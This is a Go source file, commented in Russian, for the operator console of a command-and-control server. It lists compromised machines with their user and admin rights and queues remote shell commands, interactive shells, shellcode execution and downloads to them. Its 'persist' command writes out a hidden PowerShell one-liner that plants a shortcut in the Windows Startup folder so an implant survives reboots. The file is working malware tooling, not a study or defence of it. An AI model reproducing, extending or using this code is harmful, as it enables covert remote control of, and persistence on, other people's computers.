package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"log"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"server/db"
	"server/listeners"
	"server/notify"
	"server/tasks"
)

type console struct {
	mu      sync.Mutex
	raw     bool
	history []string
	histIdx int
	line    []rune
	cursor  int

	shellAgentID string // непустой — активная интерактивная shell-сессия
	shellWaiting bool   // ждём завершения текущей команды (ввод заблокирован)
	shellTail    string // хвост накопленного вывода для детекта маркер-промпта
}

func newConsole() *console {
	return &console{}
}

func (c *console) promptStr() string {
	if c.shellAgentID != "" {
		return colMagenta + "shell " + shortID(c.shellAgentID) + "> " + colReset
	}
	return colGreen + colBold + "C2> " + colReset
}

// renderLocked перерисовывает строку приглашения. Вызывать с удержанием c.mu.
func (c *console) renderLocked() {
	fmt.Printf("\r\033[2K%s%s", c.promptStr(), string(c.line))
	if n := len(c.line) - c.cursor; n > 0 {
		fmt.Printf("\033[%dD", n)
	}
}

func (c *console) renderPrompt() {
	if !c.raw {
		return
	}
	c.mu.Lock()
	c.renderLocked()
	c.mu.Unlock()
}

// out печатает блок текста, предварительно стирая строку приглашения
// (в raw-режиме), после чего заново рисует приглашение.
func (c *console) out(s string) {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.raw {
		fmt.Print("\r\033[2K")
	}
	fmt.Print(s)
	if !strings.HasSuffix(s, "\n") {
		fmt.Print("\n")
	}
	if c.raw {
		c.renderLocked()
	}
}

func (c *console) Error(s string)   { c.out(colRed + s + colReset + "\n") }
func (c *console) Success(s string) { c.out(colGreen + s + colReset + "\n") }
func (c *console) Info(s string)    { c.out(colCyan + s + colReset + "\n") }
func (c *console) Printf(format string, a ...interface{}) {
	c.out(fmt.Sprintf(format, a...))
}

// consoleWriter направляет стандартный лог-вывод (ошибки, [result]) через
// консоль, чтобы он не ломал строку приглашения.
type consoleWriter struct{ c *console }

func (w *consoleWriter) Write(p []byte) (int, error) {
	w.c.out(string(p))
	return len(p), nil
}

// ---- line editor ----

func (c *console) runEditor(inputCh chan<- string) {
	var b [1]byte
	for {
		_, err := os.Stdin.Read(b[:])
		if err != nil {
			close(inputCh)
			return
		}

		switch b[0] {
		case 0x1b: // ESC-последовательность (стрелки)
			var c1 [1]byte
			if _, err := os.Stdin.Read(c1[:]); err != nil {
				close(inputCh)
				return
			}
			if c1[0] != '[' && c1[0] != 'O' {
				continue
			}
			var c2 [1]byte
			if _, err := os.Stdin.Read(c2[:]); err != nil {
				close(inputCh)
				return
			}
			c.mu.Lock()
			c.handleArrow(c2[0])
			c.renderLocked()
			c.mu.Unlock()

		case 0x04: // Ctrl+D на пустой строке -> выход
			c.mu.Lock()
			if len(c.line) == 0 {
				fmt.Print("\r\n")
				c.mu.Unlock()
				close(inputCh)
				return
			}
			c.mu.Unlock()

		default:
			c.mu.Lock()
			submitted, line := c.handleKey(b[0])
			if submitted {
				c.mu.Unlock()
				inputCh <- line
				continue
			}
			c.renderLocked()
			c.mu.Unlock()
		}
	}
}

func (c *console) handleKey(b byte) (bool, string) {
	switch b {
	case '\r', '\n':
		line := string(c.line)
		c.line = nil
		c.cursor = 0
		t := strings.TrimSpace(line)
		if t != "" && (len(c.history) == 0 || c.history[len(c.history)-1] != line) {
			c.history = append(c.history, line)
		}
		c.histIdx = len(c.history)
		fmt.Print("\r\n")
		return true, line

	case 0x03: // Ctrl+C — очистить строку
		c.line = nil
		c.cursor = 0
		c.histIdx = len(c.history)
		fmt.Print("^C\r\n")
		return false, ""

	case 0x08, 0x7f: // backspace
		if c.cursor > 0 {
			c.line = append(c.line[:c.cursor-1], c.line[c.cursor:]...)
			c.cursor--
			c.histIdx = len(c.history)
		}
		return false, ""

	default:
		if b >= 32 && b < 127 {
			c.line = append(c.line, 0)
			copy(c.line[c.cursor+1:], c.line[c.cursor:])
			c.line[c.cursor] = rune(b)
			c.cursor++
			c.histIdx = len(c.history)
		}
		return false, ""
	}
}

func (c *console) handleArrow(b byte) {
	switch b {
	case 'A': // вверх
		if c.histIdx > 0 {
			c.histIdx--
			c.line = []rune(c.history[c.histIdx])
			c.cursor = len(c.line)
		}
	case 'B': // вниз
		if c.histIdx < len(c.history) {
			c.histIdx++
			if c.histIdx == len(c.history) {
				c.line = nil
			} else {
				c.line = []rune(c.history[c.histIdx])
			}
			c.cursor = len(c.line)
		}
	case 'C': // вправо
		if c.cursor < len(c.line) {
			c.cursor++
		}
	case 'D': // влево
		if c.cursor > 0 {
			c.cursor--
		}
	}
}

// ---- команды ----

func (c *console) execute(args []string) bool {
	switch args[0] {
	case "help":
		c.printHelp()
	case "clear":
		c.clearScreen()
	case "list":
		c.printAgents()
	case "task":
		c.taskCmd(args)
	case "shell":
		c.shellCmd(args)
	case "persist":
		c.persistCmd(args)
	case "results":
		c.resultsCmd(args)
	case "clearDB":
		if err := db.ClearAll(); err != nil {
			c.Error("error: " + err.Error())
		} else {
			c.Success("database cleared (agents + tasks)")
		}
	case "listener":
		c.listenerCmd(args)
	case "exit":
		return true
	default:
		c.Error("unknown command: " + args[0])
	}
	return false
}

func (c *console) clearScreen() {
	c.mu.Lock()
	defer c.mu.Unlock()
	fmt.Print("\033[2J\033[H")
	if c.raw {
		c.renderLocked()
	}
}

func (c *console) printHelp() {
	line := func(cmd, desc string) string {
		return "  " + colGreen + pad(cmd, 42) + colReset + "  " + desc + "\n"
	}
	var b strings.Builder
	b.WriteString(colBold + colCyan + "commands" + colReset + "\n")
	b.WriteString(line("help", "show this help"))
	b.WriteString(line("list", "list all agents"))
	b.WriteString(line("shell <id>", "interactive shell session (over HTTPS)"))
	b.WriteString(line("persist <id> <exe_path>", "add .lnk to Startup folder (persistence)"))
	b.WriteString(line("task <id> shell start|read|stop", "shell lifecycle"))
	b.WriteString(line("task <id> shell exec <command>", "run a command in the shell"))
	b.WriteString(line("task <id> shellcode <file>", "queue a shellcode file"))
	b.WriteString(line("task <id> url <image_url>", "queue an image-url download"))
	b.WriteString(line("task <id> exit", "queue an exit task"))
	b.WriteString(line("results <id>", "show collected results"))
	b.WriteString(line("listener create <name> <host> <port> <http|https> [cert] [key]", "create listener"))
	b.WriteString(line("listener start|stop|delete <id>", "manage listeners"))
	b.WriteString(line("listener list", "list listeners"))
	b.WriteString(line("listener info <id>", "listener details"))
	b.WriteString(line("clear", "clear the screen"))
	b.WriteString(line("clearDB", "clear database (agents + tasks)"))
	b.WriteString(line("exit", "quit"))
	b.WriteString("\n" + colDim + "arrows: up/down — history, left/right — cursor" + colReset + "\n")
	c.out(b.String())
}

func (c *console) printAgents() {
	agents, err := db.AgentList()
	if err != nil {
		c.Error("error: " + err.Error())
		return
	}
	if len(agents) == 0 {
		c.Info("no agents connected")
		return
	}

	now := time.Now().Unix()

	var b strings.Builder
	b.WriteString(colBold + colCyan)
	b.WriteString(pad("ID", 12) + "  " + pad("IP", 16) + "  " + pad("HOST", 16) + "  " + pad("USER", 18) + "  " + pad("ADMIN", 6) + "  " + pad("VER", 10) + "  " + "LAST SEEN")
	b.WriteString(colReset + "\n")

	for _, a := range agents {
		info := parseAgentInfo(a.Info)
		ago := now - a.LastSeen
		if ago < 0 {
			ago = 0
		}

		admin := "no"
		adminCol := colRed
		if info["admin"] == "1" || info["admin"] == "true" {
			admin = "yes"
			adminCol = colGreen
		}

		b.WriteString(
			colCyan + pad(a.ID, 12) + colReset + "  " +
				pad(cleanIP(a.IP), 16) + "  " +
				pad(info["host"], 16) + "  " +
				pad(info["user"], 18) + "  " +
				adminCol + pad(admin, 6) + colReset + "  " +
				pad(info["version"], 10) + "  " +
				agoColor(ago) + humanAgo(ago) + colReset + "\n",
		)
	}

	c.out(b.String())
}

func (c *console) taskCmd(args []string) {
	if len(args) < 3 {
		c.Error("usage: task <agent_id> shell start|read|stop|exec <cmd> | shellcode <file> | url <image_url> | exit")
		return
	}
	agentID, ok := resolveAgentID(args[1])
	if !ok {
		c.Error("agent not found: " + args[1])
		return
	}

	switch args[2] {
	case "shell":
		if len(args) < 4 {
			c.Error("usage: task <agent_id> shell start|read|stop|exec <command>")
			return
		}
		action := args[3]
		switch action {
		case "start", "read", "stop":
			if err := tasks.TaskAdd(agentID, map[string]any{"shell": map[string]any{"action": action}}); err != nil {
				c.Error("failed to queue task: " + err.Error())
				return
			}
			c.Success("shell " + action + " queued for " + shortID(agentID))

		case "exec":
			if len(args) < 5 {
				c.Error("usage: task <agent_id> shell exec <command>")
				return
			}
			cmd := strings.Join(args[4:], " ")
			if err := tasks.TaskAdd(agentID, map[string]any{"shell": map[string]any{"action": "exec", "data": cmd}}); err != nil {
				c.Error("failed to queue task: " + err.Error())
				return
			}
			c.Success("shell exec queued for " + shortID(agentID))

		default:
			// обратная совместимость: task <id> shell <command> = exec
			cmd := strings.Join(args[3:], " ")
			if err := tasks.TaskAdd(agentID, map[string]any{"shell": map[string]any{"action": "exec", "data": cmd}}); err != nil {
				c.Error("failed to queue task: " + err.Error())
				return
			}
			c.Success("shell exec queued for " + shortID(agentID))
		}

	case "shellcode":
		if len(args) < 4 {
			c.Error("usage: task <agent_id> shellcode <filename>")
			return
		}
		fileName := args[3]
		if err := tasks.QueueShellcodeFile(agentID, fileName, 32); err != nil {
			c.Error("failed to queue shellcode: " + err.Error())
			return
		}
		c.Success("shellcode '" + fileName + "' queued for " + shortID(agentID))

	case "url":
		if len(args) < 4 {
			c.Error("usage: task <agent_id> url <image_url>")
			return
		}
		url := args[3]
		if err := tasks.ImageDownloadWithUrl(agentID, url); err != nil {
			c.Error("failed to queue image download: " + err.Error())
			return
		}
		c.Success("image url queued for " + shortID(agentID))

	case "exit":
		if err := tasks.TaskAdd(agentID, map[string]any{"exit": true}); err != nil {
			c.Error("failed to queue task: " + err.Error())
			return
		}
		c.Success("exit task queued for " + shortID(agentID))

	default:
		c.Error("unknown task type: " + args[2])
	}
}

func (c *console) resultsCmd(args []string) {
	if len(args) < 2 {
		c.Error("usage: results <agent_id>")
		return
	}
	agentID, ok := resolveAgentID(args[1])
	if !ok {
		c.Error("agent not found: " + args[1])
		return
	}
	results, err := db.ResultList(agentID)
	if err != nil {
		c.Error("error: " + err.Error())
		return
	}
	if len(results) == 0 {
		c.Info("no results for " + shortID(agentID))
		return
	}
	var b strings.Builder
	for _, r := range results {
		b.WriteString(r.Output)
		if !strings.HasSuffix(r.Output, "\n") {
			b.WriteString("\n")
		}
	}
	c.out(b.String())
}

// shellCmd запускает интерактивную shell-сессию для агента.
func (c *console) shellCmd(args []string) {
	if len(args) < 2 {
		c.Error("usage: shell <agent_id>")
		return
	}
	agentID, ok := resolveAgentID(args[1])
	if !ok {
		c.Error("agent not found: " + args[1])
		return
	}
	if c.shellAgentID != "" {
		c.Error("already in a shell session — type 'exit' first")
		return
	}
	if err := tasks.TaskAdd(agentID, map[string]any{"shell": map[string]any{"action": "start"}}); err != nil {
		c.Error("failed to queue start: " + err.Error())
		return
	}
	c.shellAgentID = agentID
	c.Info("interactive shell started for " + shortID(agentID) + " (type 'exit' to leave)")
}

// shellInput обрабатывает строку, введённую в режиме shell-сессии.
func (c *console) shellInput(line string) {
	if line == "exit" || line == "quit" {
		_ = tasks.TaskAdd(c.shellAgentID, map[string]any{"shell": map[string]any{"action": "stop"}})
		c.shellAgentID = ""
		c.shellWaiting = false
		c.shellTail = ""
		c.Info("shell session closed")
		return
	}
	if c.shellWaiting {
		c.Info("waiting for the previous command to finish...")
		return
	}
	if err := tasks.TaskAdd(c.shellAgentID, map[string]any{"shell": map[string]any{"action": "exec", "data": line}}); err != nil {
		c.Error("failed to queue command: " + err.Error())
		return
	}
	c.shellWaiting = true
	c.shellTail = ""
	// вывод приходит через события notify.Result
}

// persistCmd создаёт ярлык (.lnk) в Startup-папке текущего пользователя,
// указывающий на заданный файл. Выполняется через powershell в шелле агента.
func (c *console) persistCmd(args []string) {
	if len(args) < 3 {
		c.Error("usage: persist <agent_id> <exe_path>")
		return
	}
	agentID, ok := resolveAgentID(args[1])
	if !ok {
		c.Error("agent not found: " + args[1])
		return
	}
	exePath := strings.Join(args[2:], " ")

	// имя ярлыка = имя файла без расширения + .lnk
	name := exePath
	if idx := strings.LastIndex(name, "\\"); idx >= 0 {
		name = name[idx+1:]
	}
	if idx := strings.LastIndex(name, "."); idx > 0 {
		name = name[:idx]
	}
	if name == "" {
		name = "payload"
	}
	name += ".lnk"

	// powershell-однострочник: создать ярлык в Startup и сохранить
	ps := fmt.Sprintf(
		"$l=[Environment]::GetFolderPath('Startup')+'\\%s';$s=(New-Object -ComObject WScript.Shell).CreateShortcut($l);$s.TargetPath='%s';$s.Save()",
		name, exePath,
	)
	full := "powershell -NoProfile -WindowStyle Hidden -Command \"" + ps + "\""

	if err := tasks.TaskAdd(agentID, map[string]any{"shell": map[string]any{"action": "exec", "data": full}}); err != nil {
		c.Error("failed to queue task: " + err.Error())
		return
	}
	c.Success("persistence queued for " + shortID(agentID) + " -> " + name)
}

func (c *console) listenerCmd(args []string) {
	if len(args) < 2 {
		c.Error("usage: listener <create|start|stop|list|info|delete> ...")
		return
	}

	switch args[1] {
	case "create":
		if len(args) < 6 {
			c.Error("usage: listener create <name> <host> <port> <http|https> [cert] [key]")
			return
		}
		name, host, portStr, proto := args[2], args[3], args[4], args[5]
		port, err := strconv.Atoi(portStr)
		if err != nil {
			c.Error("invalid port: " + portStr)
			return
		}
		cert, key := "", ""
		if proto == "https" {
			if len(args) < 8 {
				c.Error("https requires cert + key")
				return
			}
			cert, key = args[6], args[7]
		}
		id, err := db.ListenerCreate(name, host, port, proto, cert, key)
		if err != nil {
			c.Error("error: " + err.Error())
			return
		}
		c.Success(fmt.Sprintf("listener %d created (%s %s:%d %s)", id, name, host, port, proto))

	case "start":
		if len(args) < 3 {
			c.Error("usage: listener start <id>")
			return
		}
		id, _ := strconv.ParseInt(args[2], 10, 64)
		if err := listeners.Start(id); err != nil {
			c.Error("error: " + err.Error())
			return
		}
		c.Success("listener started")

	case "stop":
		if len(args) < 3 {
			c.Error("usage: listener stop <id>")
			return
		}
		id, _ := strconv.ParseInt(args[2], 10, 64)
		if err := listeners.Stop(id); err != nil {
			c.Error("error: " + err.Error())
			return
		}
		c.Success("listener stopped")

	case "delete":
		if len(args) < 3 {
			c.Error("usage: listener delete <id>")
			return
		}
		id, _ := strconv.ParseInt(args[2], 10, 64)
		listeners.Stop(id)
		if err := db.ListenerDelete(id); err != nil {
			c.Error("error: " + err.Error())
			return
		}
		c.Success("listener deleted")

	case "list":
		c.printListeners()

	case "info":
		if len(args) < 3 {
			c.Error("usage: listener info <id>")
			return
		}
		id, _ := strconv.ParseInt(args[2], 10, 64)
		l, err := db.ListenerGetByID(id)
		if err != nil {
			c.Error("error: " + err.Error())
			return
		}
		if l == nil {
			c.Error("listener not found")
			return
		}
		c.out(fmt.Sprintf("ID: %d\nName: %s\nHost: %s\nPort: %d\nProtocol: %s\nStatus: %s\n",
			l.ID, l.Name, l.Host, l.Port, l.Protocol, l.Status))
		if l.ErrorMsg != "" {
			c.out("Error: " + l.ErrorMsg + "\n")
		}

	default:
		c.Error("unknown listener command: " + args[1])
	}
}

func (c *console) printListeners() {
	list, err := db.ListenerList()
	if err != nil {
		c.Error("error: " + err.Error())
		return
	}
	if len(list) == 0 {
		c.Info("no listeners")
		return
	}

	var b strings.Builder
	b.WriteString(colBold + colCyan)
	b.WriteString(pad("ID", 4) + "  " + pad("NAME", 15) + "  " + pad("HOST", 16) + "  " + pad("PORT", 6) + "  " + pad("PROTO", 6) + "  " + "STATUS")
	b.WriteString(colReset + "\n")

	for _, l := range list {
		statusCol := colYellow
		switch l.Status {
		case "active":
			statusCol = colGreen
		case "error":
			statusCol = colRed
		case "stopped":
			statusCol = colDim
		}
		b.WriteString(
			pad(strconv.FormatInt(l.ID, 10), 4) + "  " +
				pad(l.Name, 15) + "  " +
				pad(l.Host, 16) + "  " +
				pad(strconv.Itoa(l.Port), 6) + "  " +
				pad(l.Protocol, 6) + "  " +
				statusCol + l.Status + colReset + "\n",
		)
	}

	c.out(b.String())
}

// ---- события ----

func (c *console) handleEvent(ev notify.Event) {
	switch ev.Type {
	case "new_agent":
		c.notifyNewAgent(ev)
	case "result":
		if c.shellAgentID != "" && ev.AgentID == c.shellAgentID {
			// в shell-сессии — вывод как есть
			c.out(ev.Output)
			// детектим маркер-промпт -> команда завершена, разблокируем ввод
			c.shellTail += ev.Output
			if len(c.shellTail) > 16 {
				c.shellTail = c.shellTail[len(c.shellTail)-16:]
			}
			if strings.HasSuffix(strings.TrimRight(c.shellTail, "\r\n"), "__EOL__>") {
				c.shellWaiting = false
			}
		} else {
			// обычный результат — с префиксом
			c.out(colBlue + "[result] " + shortID(ev.AgentID) + ":" + colReset + "\n" + ev.Output)
		}
	}
}

func (c *console) notifyNewAgent(ev notify.Event) {
	var b strings.Builder
	b.WriteString(colBold + colGreen + "[+] New agent registered" + colReset + "\n")
	b.WriteString("  " + colCyan + "id" + colReset + "    : " + ev.AgentID + "\n")
	b.WriteString("  " + colCyan + "ip" + colReset + "    : " + cleanIP(ev.IP) + "\n")
	if ev.Info != nil {
		if v, ok := ev.Info["host"]; ok && v != nil {
			b.WriteString("  " + colCyan + "host" + colReset + "  : " + fmt.Sprint(v) + "\n")
		}
		if v, ok := ev.Info["user"]; ok && v != nil {
			b.WriteString("  " + colCyan + "user" + colReset + "  : " + fmt.Sprint(v) + "\n")
		}
		if v, ok := ev.Info["version"]; ok && v != nil {
			b.WriteString("  " + colCyan + "ver" + colReset + "   : " + fmt.Sprint(v) + "\n")
		}
		if v, ok := ev.Info["admin"]; ok && v != nil {
			admin := fmt.Sprint(v)
			if admin == "1" || admin == "true" {
				b.WriteString("  " + colCyan + "admin" + colReset + " : " + colGreen + "yes" + colReset + "\n")
			} else {
				b.WriteString("  " + colCyan + "admin" + colReset + " : " + colRed + "no" + colReset + "\n")
			}
		}
	}
	c.out(b.String())
}

// ---- вспомогательное ----

func pad(s string, w int) string {
	r := []rune(s)
	if len(r) > w {
		return string(r[:w])
	}
	return s + strings.Repeat(" ", w-len(r))
}

// cleanIP отбрасывает порт из строки вида "host:port" (RemoteAddr).
func cleanIP(s string) string {
	if host, _, err := net.SplitHostPort(s); err == nil {
		return host
	}
	return s
}

func shortID(id string) string {
	if len(id) > 8 {
		return id[:8] + "..."
	}
	return id
}

func humanAgo(sec int64) string {
	switch {
	case sec < 60:
		return fmt.Sprintf("%ds", sec)
	case sec < 3600:
		return fmt.Sprintf("%dm", sec/60)
	case sec < 86400:
		return fmt.Sprintf("%dh", sec/3600)
	default:
		return fmt.Sprintf("%dd", sec/86400)
	}
}

func agoColor(sec int64) string {
	switch {
	case sec < 60:
		return colGreen
	case sec < 300:
		return colYellow
	default:
		return colRed
	}
}

func parseAgentInfo(info string) map[string]string {
	m := map[string]string{}
	if info == "" {
		return m
	}
	var raw map[string]interface{}
	if err := json.Unmarshal([]byte(info), &raw); err != nil {
		return m
	}
	for k, v := range raw {
		m[k] = fmt.Sprint(v)
	}
	return m
}

// resolveAgentID возвращает точный ID агента либо единственное совпадение по
// префиксу (чтобы можно было указывать короткий ID из вывода `list`).
func resolveAgentID(input string) (string, bool) {
	if db.AgentExists(input) {
		return input, true
	}
	agents, err := db.AgentList()
	if err != nil {
		return "", false
	}
	var matches []string
	for _, a := range agents {
		if strings.HasPrefix(a.ID, input) {
			matches = append(matches, a.ID)
		}
	}
	if len(matches) == 1 {
		return matches[0], true
	}
	return "", false
}

// ---- точка входа ----

func GetConsole() {
	c := newConsole()

	// Направляем стандартный лог через консоль, чтобы ошибки/[result]
	// не ломали строку приглашения.
	log.SetOutput(&consoleWriter{c: c})

	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
	defer signal.Stop(sigChan)

	inputChan := make(chan string)

	fd := os.Stdin.Fd()
	restore, err := termMakeRaw(fd)
	if err == nil {
		c.raw = true
		defer restore()
		c.out(colBold + colCyan + "C2 console" + colReset + " — " + colDim + "type 'help' for commands" + colReset + "\n")
		go c.runEditor(inputChan)
	} else {
		go func() {
			r := bufio.NewReader(os.Stdin)
			for {
				line, err := r.ReadString('\n')
				if err != nil {
					close(inputChan)
					return
				}
				inputChan <- line
			}
		}()
		fmt.Println(colBold + colCyan + "C2 console" + colReset)
	}

	events := notify.Subscribe()

	for {
		if !c.raw {
			fmt.Print(c.promptStr())
		}

		select {
		case <-sigChan:
			fmt.Println()
			fmt.Println(colGreen + "Bye!" + colReset)
			return

		case input, ok := <-inputChan:
			if !ok {
				return
			}
			input = strings.TrimSpace(input)
			if input == "" {
				c.renderPrompt()
				continue
			}
			if c.shellAgentID != "" {
				c.shellInput(input)
				continue
			}
			args := strings.Fields(input)
			if c.execute(args) {
				fmt.Print(colGreen + "Bye!" + colReset + "\n")
				return
			}

		case ev := <-events:
			c.handleEvent(ev)
		}
	}
}
